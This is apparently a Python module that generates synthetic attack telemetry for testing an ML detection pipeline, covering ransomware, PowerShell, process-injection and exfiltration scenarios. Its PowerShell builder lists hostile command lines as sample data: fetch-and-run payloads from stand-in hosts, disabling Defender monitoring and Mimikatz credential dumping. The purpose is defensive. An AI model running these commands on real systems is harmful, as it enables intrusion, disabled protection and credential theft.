"""
Simulation Orchestrator
Manages simulation lifecycle: start, stop, status.
Generates realistic attack telemetry that flows through the ML detection pipeline.
"""

import threading
import time
import random
import os
from datetime import datetime
from typing import Optional, List, Dict, Any, Callable


class SimulationOrchestrator:
    def __init__(self, telemetry_callback: Optional[Callable[[dict], None]] = None):
        self._telemetry_cb = telemetry_callback
        self.running = False
        self.events_generated = 0
        self.alerts_triggered = 0
        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._started_at: Optional[str] = None
        self._active_scenario: Optional[str] = None
        self._recent_events: List[Dict[str, Any]] = []

    def list_scenarios(self) -> List[Dict]:
        return [
            {"id": "ransomware", "name": "Ransomware Encryption", "desc": "Mass file encryption simulation"},
            {"id": "powershell", "name": "PowerShell Attack", "desc": "Suspicious script execution"},
            {"id": "injection", "name": "Process Injection", "desc": "Memory injection simulation"},
            {"id": "exfiltration", "name": "Data Exfiltration", "desc": "Stealthy data extraction"},
        ]

    def start(self, scenario: str, intensity: str = "medium") -> Dict:
        if self.running:
            return {"ok": False, "error": "Simulation already running"}

        self.running = True
        self.events_generated = 0
        self.alerts_triggered = 0
        self._active_scenario = scenario
        self._stop_event.clear()
        self._started_at = datetime.utcnow().isoformat()
        self._recent_events = []

        self._thread = threading.Thread(
            target=self._generate_telemetry_loop,
            args=(scenario, intensity),
            daemon=True
        )
        self._thread.start()
        return {"ok": True, "type": scenario, "status": "started"}

    def stop(self) -> Dict:
        if not self.running:
            return {"ok": False, "error": "No simulation running"}
        self._stop_event.set()
        self.running = False
        return {"ok": True, "status": "stopped"}

    def status(self) -> Dict:
        return {
            "running": self.running,
            "events_generated": self.events_generated,
            "alerts_triggered": self.alerts_triggered,
            "scenario": self._active_scenario,
            "started_at": self._started_at,
            "recent_events": self._recent_events[-10:],
        }

    def increment_alerts(self):
        self.alerts_triggered += 1

    # ── Telemetry Generation Loop ──────────────────────────────────────
    def _generate_telemetry_loop(self, scenario: str, intensity: str):
        """Generate escalating telemetry events for any scenario."""
        steps_map = {"low": 15, "medium": 30, "high": 60}
        delay_map = {"low": 2.0, "medium": 1.0, "high": 0.5}
        total_steps = steps_map.get(intensity, 30)
        delay = delay_map.get(intensity, 1.0)

        try:
            for step in range(total_steps):
                if self._stop_event.is_set():
                    break
                phase = step / max(total_steps - 1, 1)
                payload = self._build_event(scenario, phase, step)
                self._handle_telemetry(payload)
                time.sleep(delay)
        except Exception as e:
            print(f"[SimOrchestrator] telemetry loop error: {e}")
        finally:
            self.running = False
            self._active_scenario = None

    def _handle_telemetry(self, payload: dict):
        self.events_generated += 1
        self._recent_events.append(payload)
        if len(self._recent_events) > 50:
            self._recent_events = self._recent_events[-50:]
        if self._telemetry_cb:
            try:
                self._telemetry_cb(payload)
            except Exception:
                pass

    # ── Event Builders per Scenario ────────────────────────────────────
    def _build_event(self, scenario: str, phase: float, step: int) -> Dict[str, Any]:
        base: Dict[str, Any] = {
            "timestamp": time.strftime("%H:%M:%S"),
            "step": step,
            "scenario": scenario,
            "process_id": random.randint(4000, 9000),
            "hostname": "sim-workstation",
            "ip_address": "192.168.1.100",
            "os_type": "Windows",
        }
        builder = {
            "ransomware": self._ransomware_event,
            "powershell": self._powershell_event,
            "injection": self._injection_event,
            "exfiltration": self._exfiltration_event,
        }.get(scenario, self._ransomware_event)
        base.update(builder(phase))
        return base

    # ── Ransomware ─────────────────────────────────────────────────────
    def _ransomware_event(self, phase: float) -> Dict[str, Any]:
        proc = (random.choice(["explorer.exe", "svchost.exe"]) if phase < 0.3
                else random.choice(["wannacry.exe", "lockbit.exe", "revil.exe", "conti.exe"]))
        return {
            "process_name": proc,
            "file_entropy": round(4.5 + phase * 3.4 + random.uniform(-0.1, 0.1), 4),
            "file_mod_rate": round(10 + phase * 500 + random.uniform(-10, 10), 2),
            "crypto_api_usage": int(phase * 500 + random.randint(0, 50)),
            "shadow_copy_del": 1 if phase > 0.4 else 0,
            "registry_persistence": 2 if phase > 0.7 else (1 if phase > 0.3 else 0),
            "process_anomaly_score": round(0.2 + phase * 0.75, 4),
            "files_encrypted": int(phase * 200),
            "ransom_note_created": phase > 0.8,
            "vss_deleted": phase > 0.4,
        }

    # ── PowerShell ─────────────────────────────────────────────────────
    def _powershell_event(self, phase: float) -> Dict[str, Any]:
        proc = random.choice(["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe"])
        cmds = [
            "Invoke-WebRequest -Uri http://evil.com/payload",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "-EncodedCommand SQBFAFgAIA...",
            "New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Invoke-Mimikatz -DumpCreds",
            "IEX (New-Object Net.WebClient).DownloadString('http://c2.bad/s.ps1')",
        ]
        return {
            "process_name": proc,
            "command_line": random.choice(cmds),
            "file_entropy": round(2.0 + phase * 2.5, 4),
            "file_mod_rate": round(5 + phase * 100, 2),
            "crypto_api_usage": int(phase * 100),
            "shadow_copy_del": 0,
            "registry_persistence": 2 if phase > 0.5 else 0,
            "process_anomaly_score": round(0.3 + phase * 0.6, 4),
            "is_encoded": phase > 0.3,
            "parent_child_mismatch": phase > 0.5,
        }

    # ── Process Injection ──────────────────────────────────────────────
    def _injection_event(self, phase: float) -> Dict[str, Any]:
        targets = ["lsass.exe", "csrss.exe", "winlogon.exe", "spoolsv.exe"]
        techniques = ["DLL Hollowing", "Process Hollowing", "Thread Hijacking", "APC Injection"]
        return {
            "process_name": random.choice(["inject_tool.exe", "reflective_loader.exe"]),
            "target_process": random.choice(targets),
            "injection_technique": random.choice(techniques),
            "file_entropy": round(3.0 + phase * 3.0, 4),
            "file_mod_rate": round(5 + phase * 50, 2),
            "crypto_api_usage": int(phase * 200),
            "shadow_copy_del": 0,
            "registry_persistence": 1 if phase > 0.6 else 0,
            "process_anomaly_score": round(0.4 + phase * 0.55, 4),
            "memory_region_rwx": phase > 0.2,
            "unbacked_thread": phase > 0.4,
        }

    # ── Data Exfiltration ──────────────────────────────────────────────
    def _exfiltration_event(self, phase: float) -> Dict[str, Any]:
        protocols = ["HTTPS", "DNS-over-HTTPS", "FTP", "SFTP", "Custom-TCP"]
        return {
            "process_name": random.choice(["rclone.exe", "curl.exe", "mega_sync.exe", "svchost.exe"]),
            "file_entropy": round(5.0 + phase * 2.5, 4),
            "file_mod_rate": round(20 + phase * 200, 2),
            "crypto_api_usage": int(50 + phase * 300),
            "shadow_copy_del": 0,
            "registry_persistence": 0,
            "process_anomaly_score": round(0.3 + phase * 0.6, 4),
            "bytes_exfiltrated": int(phase * 500_000_000),
            "protocol": random.choice(protocols),
            "destination_ip": f"185.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
            "files_accessed": int(phase * 1000),
        }

    @staticmethod
    def _pick_process(phase: float, malicious_names: list) -> str:
        if phase < 0.3:
            return random.choice(["explorer.exe", "svchost.exe", "taskhostw.exe"])
        return random.choice(malicious_names)
